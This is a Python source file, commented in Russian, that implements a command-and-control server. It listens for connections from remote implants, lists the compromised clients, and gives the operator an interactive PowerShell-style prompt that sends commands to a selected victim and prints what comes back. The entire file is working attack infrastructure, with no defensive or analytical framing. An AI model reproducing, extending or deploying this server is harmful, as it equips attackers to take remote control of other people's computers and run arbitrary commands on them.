import socket
import threading
import sys
import select

HOST = '0.0.0.0'  # Сервер слушает на всех интерфейсах
PORT = 40022  # Порт для входящих соединений

clients = {}  # Активные клиенты {addr: conn}
lock = threading.Lock()

def handle_client(conn, addr):
    """Обрабатывает подключение клиента в неблокирующем режиме"""
    print(f"[+] Новый клиент подключен: {addr}")
    conn.setblocking(False)  # Делаем сокет неблокирующим
    with lock:
        clients[addr] = conn  # Добавляем клиента в список активных

    try:
        while True:
            ready, _, _ = select.select([conn], [], [], 0.5)  # Проверяем, есть ли данные
            if ready:
                try:
                    data = conn.recv(4096)
                    if not data:
                        break

                    # Определяем кодировку в зависимости от ОС
                    decoded_data = data.decode('utf-8', errors='replace')
                    if sys.platform.startswith("win"):
                        decoded_data = data.decode('cp866', errors='replace')

                    print(decoded_data, end="")  # Выводим сообщение от клиента
                except (BlockingIOError, ConnectionResetError):
                    continue  # Если данных нет, продолжаем ждать
    except Exception as e:
        print(f"[!] Ошибка: {e}")
    finally:
        with lock:
            if addr in clients:
                del clients[addr]  # Удаляем клиента при отключении
        conn.close()
        print(f"[-] Клиент отключен: {addr}")

def start_c2_server():
    """Запускает C2-сервер для приема подключений"""
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((HOST, PORT))
    server.listen(5)
    print(f"[*] C2 сервер запущен на {HOST}:{PORT}")

    while True:
        conn, addr = server.accept()
        threading.Thread(target=handle_client, args=(conn, addr), daemon=True).start()

def interactive_shell(client_addr):
    """Интерактивный режим для выполнения команд"""
    conn = clients.get(client_addr)
    if not conn:
        print("[!] Клиент отключен.")
        return

    try:
        while True:
            command = input(f"PS {client_addr} > ").strip()
            if not command:
                continue
            if command.lower() == "exit":
                print("[*] Возвращаемся в главное меню.")
                break

            conn.sendall(command.encode('utf-8') + b"\n")
    except Exception as e:
        print(f"[!] Ошибка: {e}")
    finally:
        print("[*] Возвращаемся в главное меню.")

def command_interface():
    """Интерфейс командной строки для управления клиентами"""
    while True:
        command = input("C2> ").strip()

        if command.lower() == "list":
            with lock:
                if not clients:
                    print("[*] Нет активных клиентов.")
                else:
                    for i, addr in enumerate(list(clients.keys()), 1):
                        print(f"{i}. {addr}")

        elif command.lower().startswith("select"):
            try:
                _, client_index = command.split(" ")
                client_index = int(client_index) - 1
                with lock:
                    client_addr = list(clients.keys())[client_index]
                interactive_shell(client_addr)
            except Exception as e:
                print(f"[!] Ошибка: {e}")

        elif command.lower() == "help":
            print("\n[*] Доступные команды:")
            print("  list              - Показать подключенных клиентов")
            print("  select <номер>   - Выбрать клиента и войти в интерактивный режим")
            print("  exit              - Завершить работу сервера\n")

        elif command.lower() == "exit":
            confirmation = input("Вы уверены, что хотите выйти? (yes/no): ").strip().lower()
            if confirmation == "yes":
                print("[*] Завершение работы сервера...")
                break
            else:
                print("[*] Возвращаемся в главное меню.")

        else:
            print("[!] Неизвестная команда. Введите 'help' для списка команд.")

if __name__ == "__main__":
    threading.Thread(target=start_c2_server, daemon=True).start()
    command_interface()